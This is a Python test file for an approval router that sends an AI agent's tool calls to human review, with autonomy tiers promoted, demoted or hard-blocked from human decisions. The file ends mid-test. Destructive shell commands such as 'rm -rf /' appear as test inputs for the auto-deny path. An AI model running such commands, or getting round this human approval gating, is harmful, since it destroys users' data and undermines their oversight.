"""Tests for the Weft calibration tee (src/bridge/weft.py) and its wiring into
the approval path.

The integration test stands up a real local aiohttp server that mimics Weft's
FastMCP streamable-HTTP protocol (initialize → session id → initialized →
tools/call with SSE-framed responses) and asserts the client drives the full
handshake and posts well-formed weft_calibrate arguments. No network, no mocks.
"""

from __future__ import annotations

import asyncio
import json
import shlex
import sys
import time

import pytest
from aiohttp import test_utils, web

from bridge import state, weft
from bridge.approvals import ApprovalRouter
from bridge.weft import (
    _RECOMMENDATION_TO_TIER,
    WeftCalibrationClient,
    _load_weft_config,
    _load_weft_stdio_config,
    decision_to_outcome,
    is_promotion_expired,
    summarize_tool_input,
)
from tests.fakes import FakeBot


# --------------------------------------------------------------------------- #
# Pure functions
# --------------------------------------------------------------------------- #


def test_decision_to_outcome_maps_known_decisions():
    assert decision_to_outcome("allow") == "approved"
    assert decision_to_outcome("deny") == "rejected"


def test_decision_to_outcome_filters_non_judgments():
    # Timeouts and unknown decisions must NOT train the dial.
    assert decision_to_outcome("timeout") is None
    assert decision_to_outcome("") is None
    assert decision_to_outcome("something-else") is None


def test_outcome_for_plain_decisions_match_decision_to_outcome():
    from bridge.weft import outcome_for
    assert outcome_for("allow") == "approved"
    assert outcome_for("deny") == "rejected"
    assert outcome_for("timeout") is None


def test_outcome_for_discussed_deny_is_modified():
    # ❌-with-reply (Discuss) is a course-correction, not a flat reject.
    from bridge.weft import outcome_for
    assert outcome_for("deny", discussed=True) == "modified"


def test_outcome_for_discussed_only_affects_deny():
    # An 'allow' is an allow regardless of how it was resolved.
    from bridge.weft import outcome_for
    assert outcome_for("allow", discussed=True) == "approved"
    assert outcome_for("timeout", discussed=True) is None


def test_is_promotion_expired_fresh_is_live():
    now = 1_000_000
    assert is_promotion_expired(now - 3 * 86400, now, 7) is False  # 3d old, 7d TTL


def test_is_promotion_expired_old_is_expired():
    now = 1_000_000
    assert is_promotion_expired(now - 8 * 86400, now, 7) is True  # 8d old, 7d TTL


def test_is_promotion_expired_boundary_exactly_at_ttl_is_live():
    now = 1_000_000
    # Exactly at the TTL is NOT expired — only strictly older expires.
    assert is_promotion_expired(now - 7 * 86400, now, 7) is False


def test_is_promotion_expired_none_is_expired():
    # No bridge record of the promotion → fail-safe: treat as expired (re-earn).
    assert is_promotion_expired(None, 1_000_000, 7) is True


def test_is_promotion_expired_ttl_zero_disables():
    # ttl<=0 disables expiry entirely — even an untracked (None) promotion is live.
    assert is_promotion_expired(None, 1_000_000, 0) is False
    assert is_promotion_expired(1, 10**9, 0) is False
    assert is_promotion_expired(None, 1_000_000, -1) is False


def test_summarize_tool_input_prefers_command_for_bash():
    desc = summarize_tool_input("Bash", {"command": "rm -rf /tmp/x", "description": "cleanup"})
    assert desc == "Bash: rm -rf /tmp/x"


def test_summarize_tool_input_prefers_path_for_file_ops():
    assert summarize_tool_input("Edit", {"file_path": "/a/b.py", "old_string": "x"}) == "Edit: /a/b.py"
    assert summarize_tool_input("Write", {"file_path": "/a/c.py", "content": "..."}) == "Write: /a/c.py"


def test_summarize_tool_input_falls_back_to_json():
    desc = summarize_tool_input("WebFetch", {"url": "https://example.com"})
    assert desc.startswith("WebFetch: ")
    assert "example.com" in desc


def test_summarize_tool_input_truncates_long_descriptions():
    desc = summarize_tool_input("Bash", {"command": "x" * 1000})
    assert len(desc) <= 300 + len("Bash: ")
    assert desc.endswith("…")


def test_summarize_tool_input_handles_empty():
    assert summarize_tool_input("Read", {}) == "Read"


def test_parse_sse_extracts_data_line():
    body = 'event: message\ndata: {"jsonrpc":"2.0","id":2,"result":{"ok":true}}\n\n'
    parsed = WeftCalibrationClient._parse_sse(body)
    assert parsed["result"] == {"ok": True}


def test_parse_sse_falls_back_to_plain_json():
    assert WeftCalibrationClient._parse_sse('{"a":1}')["a"] == 1


def test_parse_sse_returns_none_on_garbage():
    assert WeftCalibrationClient._parse_sse("") is None
    assert WeftCalibrationClient._parse_sse("not json") is None


def test_load_weft_config_prefers_env(monkeypatch):
    monkeypatch.setenv(weft.WEFT_MCP_URL_ENV, "https://env.example/mcp")
    monkeypatch.setenv(weft.WEFT_MCP_TOKEN_ENV, "env-token")
    assert _load_weft_config() == ("https://env.example/mcp", "env-token")


def test_load_weft_config_falls_back_to_claude_json(monkeypatch, tmp_path):
    monkeypatch.delenv(weft.WEFT_MCP_URL_ENV, raising=False)
    monkeypatch.delenv(weft.WEFT_MCP_TOKEN_ENV, raising=False)
    fake_cfg = tmp_path / ".claude.json"
    fake_cfg.write_text(
        json.dumps(
            {
                "mcpServers": {
                    "weft": {
                        "type": "http",
                        "url": "https://cfg.example/mcp",
                        "headersHelper": "echo '{\"Authorization\": \"Bearer cfg-token-123\"}'",
                    }
                }
            }
        )
    )
    monkeypatch.setattr(weft, "_GLOBAL_CLAUDE_CONFIG", fake_cfg)
    assert _load_weft_config() == ("https://cfg.example/mcp", "cfg-token-123")


def test_load_weft_config_returns_none_when_unavailable(monkeypatch, tmp_path):
    monkeypatch.delenv(weft.WEFT_MCP_URL_ENV, raising=False)
    monkeypatch.delenv(weft.WEFT_MCP_TOKEN_ENV, raising=False)
    monkeypatch.setattr(weft, "_GLOBAL_CLAUDE_CONFIG", tmp_path / "does-not-exist.json")
    assert _load_weft_config() is None


def test_from_env_or_config_returns_none_when_unconfigured(monkeypatch, tmp_path):
    monkeypatch.delenv(weft.WEFT_MCP_URL_ENV, raising=False)
    monkeypatch.delenv(weft.WEFT_MCP_TOKEN_ENV, raising=False)
    monkeypatch.setattr(weft, "_GLOBAL_CLAUDE_CONFIG", tmp_path / "nope.json")
    assert WeftCalibrationClient.from_env_or_config() is None


# --------------------------------------------------------------------------- #
# Fake Weft MCP server — exercises the real wire protocol
# --------------------------------------------------------------------------- #


def _sse(payload: dict) -> web.Response:
    body = f"event: message\ndata: {json.dumps(payload)}\n\n"
    return web.Response(text=body, content_type="text/event-stream")


def make_fake_weft_app() -> tuple[web.Application, dict]:
    """A minimal stand-in for Weft's FastMCP streamable-HTTP endpoint.

    Returns (app, state) where state records observed tool calls and lets a test
    toggle a stale-session response on the first tools/call.
    """
    state_box: dict = {
        "tool_calls": [],  # records every tools/call params
        "session_counter": 0,
        "fail_first_call_with_stale_session": False,
        "calls_seen": 0,
        # structured payload the fake returns for weft_autonomy_check; tests set this.
        "autonomy_response": {"action": "Bash", "tier": "earned", "permitted": False, "requires_approval": True, "blocked": False},
        # structured payload the fake returns for weft_calibrate; tests set this to
        # exercise promote/demote recommendations. Default: no actionable change.
        "calibrate_response": {"success": True, "record": {}, "tier_evaluation": {"recommendation": "no_change"}},
    }

    async def handler(request: web.Request) -> web.Response:
        body = await request.json()
        method = body.get("method")

        if method == "initialize":
            state_box["session_counter"] += 1
            sid = f"sess-{state_box['session_counter']}"
            resp = _sse({"jsonrpc": "2.0", "id": body.get("id"), "result": {"protocolVersion": "2025-06-18", "capabilities": {}}})
            resp.headers["mcp-session-id"] = sid
            return resp

        if method == "notifications/initialized":
            return web.Response(status=202)

        if method == "tools/call":
            sid = request.headers.get("mcp-session-id")
            # Optionally simulate a stale session on the first tools/call.
            if state_box["fail_first_call_with_stale_session"] and state_box["calls_seen"] == 0:
                state_box["calls_seen"] += 1
                return web.json_response(
                    {"jsonrpc": "2.0", "id": "server-error", "error": {"code": -32600, "message": "Missing session ID"}},
                    status=400,
                )
            state_box["calls_seen"] += 1
            params = body.get("params") or {}
            state_box["tool_calls"].append({"session_id": sid, "params": params})
            name = params.get("name")
            args = params.get("arguments") or {}
            if name == "weft_autonomy_check":
                payload = state_box["autonomy_response"]
            elif name == "weft_calibrate":
                payload = state_box["calibrate_response"]
            elif name == "weft_autonomy_set":
                payload = {"success": True, "policy": {"id": "weft-newpolicy", "action": args.get("action"), "tier": args.get("tier")}}
            elif name == "weft_autonomy_calibrate":
                payload = {"success": True, "policy": {"id": args.get("policy_id"), "tier": args.get("new_tier")}}
            else:
                payload = {"outcome": "approved", "tier": "earned"}
            return _sse(
                {
                    "jsonrpc": "2.0",
                    "id": body.get("id"),
                    "result": {
                        "content": [{"type": "text", "text": json.dumps(payload)}],
                        "structuredContent": payload,
                    },
                }
            )

        return web.json_response({"error": "unexpected method"}, status=400)

    app = web.Application()
    app.router.add_post("/mcp", handler)
    return app, state_box


@pytest.mark.asyncio
async def test_calibrate_drives_full_handshake_and_posts_args():
    app, srv_state = make_fake_weft_app()
    server = test_utils.TestServer(app)
    await server.start_server()
    try:
        url = str(server.make_url("/mcp"))
        client = WeftCalibrationClient(url, "test-token", project="untitled_app_goose")
        ok = await client.calibrate(
            action_category="Bash",
            action_description="Bash: ls -la",
            outcome="approved",
            context={"request_id": "req-1", "task_id": "task-1"},
        )
        # calibrate now returns Weft's structured payload (not a bare bool).
        assert ok is not None
        assert len(srv_state["tool_calls"]) == 1
        call = srv_state["tool_calls"][0]
        assert call["session_id"] == "sess-1"
        args = call["params"]["arguments"]
        assert call["params"]["name"] == "weft_calibrate"
        assert args["action_category"] == "Bash"
        assert args["action_description"] == "Bash: ls -la"
        assert args["outcome"] == "approved"
        assert args["project_id"] == "untitled_app_goose"
        assert args["context"]["request_id"] == "req-1"
    finally:
        await server.close()


@pytest.mark.asyncio
async def test_calibrate_reuses_session_across_calls():
    app, srv_state = make_fake_weft_app()
    server = test_utils.TestServer(app)
    await server.start_server()
    try:
        url = str(server.make_url("/mcp"))
        client = WeftCalibrationClient(url, "test-token")
        assert await client.calibrate(action_category="Read", action_description="Read: a", outcome="approved")
        assert await client.calibrate(action_category="Read", action_description="Read: b", outcome="rejected")
        # Only ONE handshake → both calls share the same session id.
        assert srv_state["session_counter"] == 1
        assert [c["session_id"] for c in srv_state["tool_calls"]] == ["sess-1", "sess-1"]
    finally:
        await server.close()


@pytest.mark.asyncio
async def test_calibrate_rehandshakes_on_stale_session():
    app, srv_state = make_fake_weft_app()
    srv_state["fail_first_call_with_stale_session"] = True
    server = test_utils.TestServer(app)
    await server.start_server()
    try:
        url = str(server.make_url("/mcp"))
        client = WeftCalibrationClient(url, "test-token")
        ok = await client.calibrate(action_category="Bash", action_description="Bash: x", outcome="approved")
        assert ok is not None
        # Two handshakes: the initial one, then a re-handshake after the stale-session 400.
        assert srv_state["session_counter"] == 2
        assert len(srv_state["tool_calls"]) == 1
        assert srv_state["tool_calls"][0]["session_id"] == "sess-2"
    finally:
        await server.close()


@pytest.mark.asyncio
async def test_calibrate_best_effort_on_unreachable_endpoint():
    # Nothing listening here → must return None, not raise.
    client = WeftCalibrationClient("http://127.0.0.1:1/mcp", "test-token", timeout=1.0)
    assert await client.calibrate(action_category="Bash", action_description="x", outcome="approved") is None


@pytest.mark.asyncio
async def test_force_demote_demotes_always_via_calibrate():
    # An always-tier policy is force-demoted to 'earned' by calibrating the
    # existing policy in place (not by spinning a new one).
    app, srv_state = make_fake_weft_app()
    srv_state["autonomy_response"] = {
        "action": "Read", "tier": "always", "permitted": True,
        "requires_approval": False, "blocked": False, "policy_id": "weft-pol-1",
    }
    server = test_utils.TestServer(app)
    await server.start_server()
    try:
        client = WeftCalibrationClient(str(server.make_url("/mcp")), "test-token")
        result = await client.force_demote("Read", reason="single regret")
        assert result == "earned"
        calibrate_calls = [
            c for c in srv_state["tool_calls"]
            if c["params"]["name"] == "weft_autonomy_calibrate"
        ]
        assert len(calibrate_calls) == 1
        args = calibrate_calls[0]["params"]["arguments"]
        assert args["policy_id"] == "weft-pol-1"
        assert args["new_tier"] == "earned"
    finally:
        await server.close()


@pytest.mark.asyncio
async def test_force_demote_noop_on_earned():
    # Already at/below target → nothing to pull back, and no policy write happens.
    app, srv_state = make_fake_weft_app()
    srv_state["autonomy_response"] = {
        "action": "Read", "tier": "earned", "permitted": False,
        "requires_approval": True, "blocked": False, "policy_id": "weft-pol-2",
    }
    server = test_utils.TestServer(app)
    await server.start_server()
    try:
        client = WeftCalibrationClient(str(server.make_url("/mcp")), "test-token")
        assert await client.force_demote("Read") is None
        assert not [
            c for c in srv_state["tool_calls"]
            if c["params"]["name"] == "weft_autonomy_calibrate"
        ]
    finally:
        await server.close()


@pytest.mark.asyncio
async def test_force_demote_leaves_never_untouched():
    # never-tier is an immutable hard stop — force_demote must never touch it.
    app, srv_state = make_fake_weft_app()
    srv_state["autonomy_response"] = {
        "action": "Bash:net", "tier": "never", "permitted": False,
        "requires_approval": True, "blocked": True, "policy_id": "weft-pol-3",
    }
    server = test_utils.TestServer(app)
    await server.start_server()
    try:
        client = WeftCalibrationClient(str(server.make_url("/mcp")), "test-token")
        assert await client.force_demote("Bash:net") is None
        assert not [
            c for c in srv_state["tool_calls"]
            if c["params"]["name"] == "weft_autonomy_calibrate"
        ]
    finally:
        await server.close()


# --------------------------------------------------------------------------- #
# End-to-end tee through ApprovalRouter
# --------------------------------------------------------------------------- #


async def _drain_bg(router) -> None:
    """Await every fire-and-forget tee/apply task the router spawned to completion.

    The tee+apply runs off the approval path via asyncio.create_task; with the
    promotion-gate/TTL work it now does real DB round-trips, so a bare sleep(0)
    no longer reliably spans it. Draining the tracked task set is deterministic.
    """
    for _ in range(100):
        tasks = [t for t in router._bg_tasks if not t.done()]
        if not tasks:
            return
        await asyncio.gather(*tasks, return_exceptions=True)
        await asyncio.sleep(0)


class _RecordingWeft:
    """A real recording stand-in (not a mock) for the calibration client."""

    def __init__(
        self,
        autonomy_info: dict | None = None,
        calibrate_payload: dict | None = None,
        autonomy_by_action: dict[str, dict] | None = None,
    ):
        self.calls: list[dict] = []
        self.autonomy_queries: list[str] = []
        self.applied: list[dict] = []  # records apply_recommendation calls
        self.demoted: list[dict] = []  # records force_demote calls
        self._autonomy_info = autonomy_info  # None → autonomy_check returns None
        # Per-action override: lets a test return different tiers for the parent
        # tool vs its sub-class (e.g. Bash=never, Bash:read=always) to exercise
        # the bypass guard. Falls back to _autonomy_info for unlisted actions.
        self._autonomy_by_action = autonomy_by_action
        # By default calibrate recommends no change, so the apply step is a no-op
        # unless a test opts into a promote/demote recommendation.
        self._calibrate_payload = calibrate_payload or {
            "success": True,
            "tier_evaluation": {"recommendation": "no_change"},
        }

    async def calibrate(self, **kwargs):
        self.calls.append(kwargs)
        return self._calibrate_payload

    async def autonomy_check(self, action: str):
        self.autonomy_queries.append(action)
        if self._autonomy_by_action is not None and action in self._autonomy_by_action:
            return self._autonomy_by_action[action]
        return self._autonomy_info

    async def apply_recommendation(self, action: str, recommendation: str, *, reason=None):
        self.applied.append({"action": action, "recommendation": recommendation, "reason": reason})
        return _RECOMMENDATION_TO_TIER.get(recommendation)

    def _tier_for(self, action: str) -> dict | None:
        """Resolve an action's simulated tier WITHOUT recording a query (so
        force_demote doesn't pollute autonomy_queries assertions)."""
        if self._autonomy_by_action is not None and action in self._autonomy_by_action:
            return self._autonomy_by_action[action]
        return self._autonomy_info

    async def force_demote(self, action: str, *, reason=None):
        self.demoted.append({"action": action, "reason": reason})
        info = self._tier_for(action)
        if info and not info.get("blocked") and info.get("tier") == "always":
            return "earned"
        return None


@pytest.mark.asyncio
async def test_tee_fires_on_allow(tmp_path):
    conn = await state.open_db(tmp_path / "t.db")
    await state.upsert_task(conn, "task-1", 1001, "/tmp", "running")
    bot = FakeBot()
    recorder = _RecordingWeft()
    router = ApprovalRouter(bot, conn, timeout=10.0, weft_client=recorder)

    async def react():
        await asyncio.sleep(0.05)
        pending = list(router._by_request_id.values())
        if pending and pending[0].message_id:
            await router.resolve_by_reaction(pending[0].message_id, "✅", False)

    task = asyncio.create_task(react())
    decision, _ = await router.request_permission(
        request_id="req-1", task_id="task-1", thread_id=1001,
        tool_name="Bash", tool_input={"command": "ls"},
    )
    await task
    # Let the fire-and-forget tee task run.
    await asyncio.sleep(0)
    assert decision == "allow"
    assert len(recorder.calls) == 1
    call = recorder.calls[0]
    # Bash is sub-classed: `ls` trains the read dial, not "Bash" as a whole.
    assert call["action_category"] == "Bash:read"
    assert call["outcome"] == "approved"
    assert call["action_description"] == "Bash: ls"
    assert call["context"]["request_id"] == "req-1"
    await state.close_db(conn)


@pytest.mark.asyncio
async def test_discuss_reply_tees_as_modified(tmp_path):
    # The user replies with a course-correction instead of a bare ❌ → 'modified',
    # and the reply text is preserved as user_feedback on the calibration record.
    conn = await state.open_db(tmp_path / "t.db")
    await state.upsert_task(conn, "task-d", 2001, "/tmp", "running")
    bot = FakeBot()
    recorder = _RecordingWeft()
    router = ApprovalRouter(bot, conn, timeout=10.0, weft_client=recorder)

    async def reply():
        await asyncio.sleep(0.05)
        await router.resolve_by_text(2001, "use ripgrep instead of grep", False)

    task = asyncio.create_task(reply())
    decision, reason = await router.request_permission(
        request_id="req-d", task_id="task-d", thread_id=2001,
        tool_name="Bash", tool_input={"command": "grep -r x ."},
    )
    await task
    await asyncio.sleep(0)
    # Claude still gets a deny (tool doesn't run as proposed) + the steer as the reason.
    assert decision == "deny"
    assert reason == "use ripgrep instead of grep"
    assert len(recorder.calls) == 1
    call = recorder.calls[0]
    assert call["outcome"] == "modified"
    assert call["context"]["user_feedback"] == "use ripgrep instead of grep"
    await state.close_db(conn)


@pytest.mark.asyncio
async def test_flat_deny_reaction_stays_rejected(tmp_path):
    # A bare ❌ (no reply) remains a flat 'rejected', with no user_feedback.
    conn = await state.open_db(tmp_path / "t.db")
    await state.upsert_task(conn, "task-r", 2002, "/tmp", "running")
    bot = FakeBot()
    recorder = _RecordingWeft()
    router = ApprovalRouter(bot, conn, timeout=10.0, weft_client=recorder)

    async def react():
        await asyncio.sleep(0.05)
        pending = list(router._by_request_id.values())
        if pending and pending[0].message_id:
            await router.resolve_by_reaction(pending[0].message_id, "❌", False)

    task = asyncio.create_task(react())
    decision, _ = await router.request_permission(
        request_id="req-r", task_id="task-r", thread_id=2002,
        tool_name="Bash", tool_input={"command": "rm x"},
    )
    await task
    await asyncio.sleep(0)
    assert decision == "deny"
    assert len(recorder.calls) == 1
    assert recorder.calls[0]["outcome"] == "rejected"
    assert "user_feedback" not in recorder.calls[0]["context"]
    await state.close_db(conn)


@pytest.mark.asyncio
async def test_tee_skips_on_timeout(tmp_path):
    conn = await state.open_db(tmp_path / "t.db")
    await state.upsert_task(conn, "task-2", 1002, "/tmp", "running")
    bot = FakeBot()
    recorder = _RecordingWeft()
    # Tiny timeout, never react → decision resolves to ('deny', 'approval timed out').
    router = ApprovalRouter(bot, conn, timeout=0.1, weft_client=recorder)

    decision, reason = await router.request_permission(
        request_id="req-2", task_id="task-2", thread_id=1002,
        tool_name="Bash", tool_input={"command": "ls"},
    )
    await asyncio.sleep(0)
    assert decision == "deny"
    assert reason == "approval timed out"
    # A timeout is the user's absence, not a judgment — the dial must not learn from it.
    assert recorder.calls == []
    await state.close_db(conn)


@pytest.mark.asyncio
async def test_autonomy_check_over_the_wire():
    app, srv_state = make_fake_weft_app()
    srv_state["autonomy_response"] = {
        "action": "Bash", "tier": "always", "permitted": True,
        "requires_approval": False, "blocked": False,
    }
    server = test_utils.TestServer(app)
    await server.start_server()
    try:
        client = WeftCalibrationClient(str(server.make_url("/mcp")), "test-token")
        info = await client.autonomy_check("Bash")
        assert info["tier"] == "always"
        assert info["permitted"] is True
        assert srv_state["tool_calls"][0]["params"]["name"] == "weft_autonomy_check"
        assert srv_state["tool_calls"][0]["params"]["arguments"] == {"action": "Bash"}
    finally:
        await server.close()


@pytest.mark.asyncio
async def test_autonomy_check_returns_none_on_unreachable():
    client = WeftCalibrationClient("http://127.0.0.1:1/mcp", "test-token", timeout=1.0)
    assert await client.autonomy_check("Bash") is None


# --- Loop-closer: auto-allow / auto-deny through ApprovalRouter --------------- #


_ALWAYS = {"tier": "always", "permitted": True, "requires_approval": False, "blocked": False}
_NEVER = {"tier": "never", "permitted": False, "requires_approval": True, "blocked": True}
_EARNED = {"tier": "earned", "permitted": False, "requires_approval": True, "blocked": False}


@pytest.mark.asyncio
async def test_auto_allow_short_circuits_without_discord(tmp_path):
    conn = await state.open_db(tmp_path / "t.db")
    await state.upsert_task(conn, "task-1", 1001, "/tmp", "running")
    bot = FakeBot()
    recorder = _RecordingWeft(autonomy_info=_ALWAYS)
    router = ApprovalRouter(bot, conn, timeout=10.0, weft_client=recorder, autonomy_enabled=True)
    # A real 'always' tier only exists because the bridge promoted it, which
    # records a fresh promotion timestamp; seed that so it isn't TTL-expired.
    await state.mark_promoted(conn, "Bash:read")

    # No reaction is triggered — if this didn't short-circuit, it would hang until timeout.
    decision, reason = await router.request_permission(
        request_id="req-1", task_id="task-1", thread_id=1001,
        tool_name="Bash", tool_input={"command": "ls"},
    )
    await asyncio.sleep(0)
    assert decision == "allow"
    assert reason.startswith("auto-approved")
    # Bash gating checks the parent (for a blanket never) then the sub-class.
    assert recorder.autonomy_queries == ["Bash", "Bash:read"]
    # Auto-decisions are the dial's output, not training signal → NOT teed.
    assert recorder.calls == []
    # But they ARE logged for the manual-fraction audit metric.
    rows = await state.list_approvals_for_task(conn, "task-1")
    assert len(rows) == 1 and rows[0].decision == "allow"
    assert rows[0].decision_reason.startswith("auto-approved")
    # And the user sees a transparency notice (non-blocking), not an approval prompt.
    posts = bot.get_post_calls()
    assert len(posts) == 1 and "auto-allow" in posts[0]["content"]
    await state.close_db(conn)


@pytest.mark.asyncio
async def test_auto_deny_on_never_tier(tmp_path):
    conn = await state.open_db(tmp_path / "t.db")
    await state.upsert_task(conn, "task-2", 1002, "/tmp", "running")
    bot = FakeBot()
    recorder = _RecordingWeft(autonomy_info=_NEVER)
    router = ApprovalRouter(bot, conn, timeout=10.0, weft_client=recorder, autonomy_enabled=True)

    decision, reason = await router.request_permission(
        request_id="req-2", task_id="task-2", thread_id=1002,
        tool_name="Bash", tool_input={"command": "rm -rf /"},
    )
    assert decision == "deny"
    assert reason.startswith("auto-denied")
    assert recorder.calls == []  # not teed
    rows = await state.list_approvals_for_task(conn, "task-2")
    assert len(rows) == 1 and rows[0].decision == "deny"
    await state.close_db(conn)


@pytest.mark.asyncio
async def test_earned_tier_falls_through_to_human(tmp_path):
    conn = await state.open_db(tmp_path / "t.db")
    await state.upsert_task(conn, "task-3", 1003, "/tmp", "running")
    bot = FakeBot()
    recorder = _RecordingWeft(autonomy_info=_EARNED)
    router = ApprovalRouter(bot, conn, timeout=10.0, weft_client=recorder, autonomy_enabled=True)

    async def react():
        await asyncio.sleep(0.05)
        pending = list(router._by_request_id.values())
        if pending and pending[0].message_id:
            await router.resolve_by_reaction(pending[0].message_id, "✅", False)

    task = asyncio.create_task(react())
    decision, reason = await router.request_permission(
        request_id="req-3", task_id="task-3", thread_id=1003,
        tool_name="Bash", tool_input={"command": "ls"},
    )
    await task
    await asyncio.sleep(0)
    assert recorder.autonomy_queries == ["Bash", "Bash:read"]  # the dial was consulted...
    assert decision == "allow" and reason == "approved via reaction"  # ...but the human decided
    # A genuine human decision IS teed to train the dial.
    assert len(recorder.calls) == 1 and recorder.calls[0]["outcome"] == "approved"
    await state.close_db(conn)


@pytest.mark.asyncio
async def test_autonomy_disabled_never_queries_weft(tmp_path):
    conn = await state.open_db(tmp_path / "t.db")
    await state.upsert_task(conn, "task-4", 1004, "/tmp", "running")
    bot = FakeBot()
    recorder = _RecordingWeft(autonomy_info=_ALWAYS)  # would auto-allow if checked
    router = ApprovalRouter(bot, conn, timeout=10.0, weft_client=recorder, autonomy_enabled=False)

    async def react():
        await asyncio.sleep(0.05)
        pending = list(router._by_request_id.values())
        if pending and pending[0].message_id:
            await router.resolve_by_reaction(pending[0].message_id, "✅", False)

    task = asyncio.create_task(react())
    decision, _ = await router.request_permission(
        request_id="req-4", task_id="task-4", thread_id=1004,
        tool_name="Bash", tool_input={"command": "ls"},
    )
    await task
    assert decision == "allow"
    assert recorder.autonomy_queries == []  # gating off → never consulted
    await state.close_db(conn)


@pytest.mark.asyncio
async def test_autonomy_unreachable_falls_through_to_human(tmp_path):
    # weft.autonomy_check returns None (couldn't decide) → must ask, never fail-open.
    conn = await state.open_db(tmp_path / "t.db")
    await state.upsert_task(conn, "task-5", 1005, "/tmp", "running")
    bot = FakeBot()
    recorder = _RecordingWeft(autonomy_info=None)
    router = ApprovalRouter(bot, conn, timeout=10.0, weft_client=recorder, autonomy_enabled=True)

    async def react():
        await asyncio.sleep(0.05)
        pending = list(router._by_request_id.values())
        if pending and pending[0].message_id:
            await router.resolve_by_reaction(pending[0].message_id, "❌", False)

    task = asyncio.create_task(react())
    decision, _ = await router.request_permission(
        request_id="req-5", task_id="task-5", thread_id=1005,
        tool_name="Bash", tool_input={"command": "ls"},
    )
    await task
    assert recorder.autonomy_queries == ["Bash", "Bash:read"]
    assert decision == "deny"  # the human was asked and said no
    await state.close_db(conn)


@pytest.mark.asyncio
async def test_tee_noop_when_weft_disabled(tmp_path):
    # weft_client=None (the default) → no tee, approval path unaffected.
    conn = await state.open_db(tmp_path / "t.db")
    await state.upsert_task(conn, "task-3", 1003, "/tmp", "running")
    bot = FakeBot()
    router = ApprovalRouter(bot, conn, timeout=10.0)

    async def react():
        await asyncio.sleep(0.05)
        pending = list(router._by_request_id.values())
        if pending and pending[0].message_id:
            await router.resolve_by_reaction(pending[0].message_id, "✅", False)

    task = asyncio.create_task(react())
    decision, _ = await router.request_permission(
        request_id="req-3", task_id="task-3", thread_id=1003,
        tool_name="Bash", tool_input={"command": "ls"},
    )
    await task
    assert decision == "allow"  # tee being absent doesn't break anything
    await state.close_db(conn)


# --------------------------------------------------------------------------- #
# Closing the loop: calibrate surfaces a recommendation, apply persists a tier
# --------------------------------------------------------------------------- #


@pytest.mark.asyncio
async def test_calibrate_surfaces_tier_evaluation():
    # The structured payload — including Weft's promote/demote recommendation —
    # must reach the caller; that's what lets the bridge close the loop.
    app, srv_state = make_fake_weft_app()
    srv_state["calibrate_response"] = {
        "success": True,
        "tier_evaluation": {"recommendation": "promote", "reason": "5/5 approvals"},
    }
    server = test_utils.TestServer(app)
    await server.start_server()
    try:
        client = WeftCalibrationClient(str(server.make_url("/mcp")), "test-token")
        payload = await client.calibrate(
            action_category="Bash", action_description="Bash: ls", outcome="approved"
        )
        assert payload["tier_evaluation"]["recommendation"] == "promote"
    finally:
        await server.close()


def _names(srv_state) -> list[str]:
    return [c["params"]["name"] for c in srv_state["tool_calls"]]


@pytest.mark.asyncio
async def test_apply_promote_creates_policy_when_none_exists():
    # policy_id=null (fresh tool) → must CREATE a policy via weft_autonomy_set.
    app, srv_state = make_fake_weft_app()
    srv_state["autonomy_response"] = {
        "action": "Bash", "tier": "earned", "permitted": False,
        "requires_approval": True, "blocked": False, "policy_id": None,
    }
    server = test_utils.TestServer(app)
    await server.start_server()
    try:
        client = WeftCalibrationClient(str(server.make_url("/mcp")), "test-token")
        applied = await client.apply_recommendation("Bash", "promote")
        assert applied == "always"
        assert _names(srv_state) == ["weft_autonomy_check", "weft_autonomy_set"]
        set_args = srv_state["tool_calls"][1]["params"]["arguments"]
        assert set_args["action"] == "Bash" and set_args["tier"] == "always"
    finally:
        await server.close()


@pytest.mark.asyncio
async def test_apply_promote_updates_existing_policy_in_place():
    # An existing policy → UPDATE in place via weft_autonomy_calibrate (no dup row).
    app, srv_state = make_fake_weft_app()
    srv_state["autonomy_response"] = {
        "action": "Bash", "tier": "earned", "permitted": False,
        "requires_approval": True, "blocked": False, "policy_id": "weft-existing",
    }
    server = test_utils.TestServer(app)
    await server.start_server()
    try:
        client = WeftCalibrationClient(str(server.make_url("/mcp")), "test-token")
        applied = await client.apply_recommendation("Bash", "promote")
        assert applied == "always"
        assert _names(srv_state) == ["weft_autonomy_check", "weft_autonomy_calibrate"]
        cal_args = srv_state["tool_calls"][1]["params"]["arguments"]
        assert cal_args["policy_id"] == "weft-existing" and cal_args["new_tier"] == "always"
    finally:
        await server.close()


@pytest.mark.asyncio
async def test_apply_is_idempotent_when_already_at_target():
    # Already 'always' → no second write at all (prevents duplicate-policy spam).
    app, srv_state = make_fake_weft_app()
    srv_state["autonomy_response"] = {
        "action": "Bash", "tier": "always", "permitted": True,
        "requires_approval": False, "blocked": False, "policy_id": "weft-x",
    }
    server = test_utils.TestServer(app)
    await server.start_server()
    try:
        client = WeftCalibrationClient(str(server.make_url("/mcp")), "test-token")
        applied = await client.apply_recommendation("Bash", "promote")
        assert applied is None
        assert _names(srv_state) == ["weft_autonomy_check"]  # read only, no write
    finally:
        await server.close()


@pytest.mark.asyncio
async def test_apply_never_tier_is_left_untouched():
    # A never-tier hard stop must never be auto-promoted.
    app, srv_state = make_fake_weft_app()
    srv_state["autonomy_response"] = {
        "action": "Bash", "tier": "never", "permitted": False,
        "requires_approval": True, "blocked": True, "policy_id": "weft-never",
    }
    server = test_utils.TestServer(app)
    await server.start_server()
    try:
        client = WeftCalibrationClient(str(server.make_url("/mcp")), "test-token")
        applied = await client.apply_recommendation("Bash", "promote")
        assert applied is None
        assert _names(srv_state) == ["weft_autonomy_check"]  # no write
    finally:
        await server.close()


@pytest.mark.asyncio
async def test_apply_demote_lowers_existing_policy_to_earned():
    app, srv_state = make_fake_weft_app()
    srv_state["autonomy_response"] = {
        "action": "Bash", "tier": "always", "permitted": True,
        "requires_approval": False, "blocked": False, "policy_id": "weft-trusted",
    }
    server = test_utils.TestServer(app)
    await server.start_server()
    try:
        client = WeftCalibrationClient(str(server.make_url("/mcp")), "test-token")
        applied = await client.apply_recommendation("Bash", "demote")
        assert applied == "earned"
        cal_args = srv_state["tool_calls"][1]["params"]["arguments"]
        assert cal_args["policy_id"] == "weft-trusted" and cal_args["new_tier"] == "earned"
    finally:
        await server.close()


@pytest.mark.asyncio
async def test_apply_no_change_does_nothing():
    app, srv_state = make_fake_weft_app()
    server = test_utils.TestServer(app)
    await server.start_server()
    try:
        client = WeftCalibrationClient(str(server.make_url("/mcp")), "test-token")
        applied = await client.apply_recommendation("Bash", "no_change")
        assert applied is None
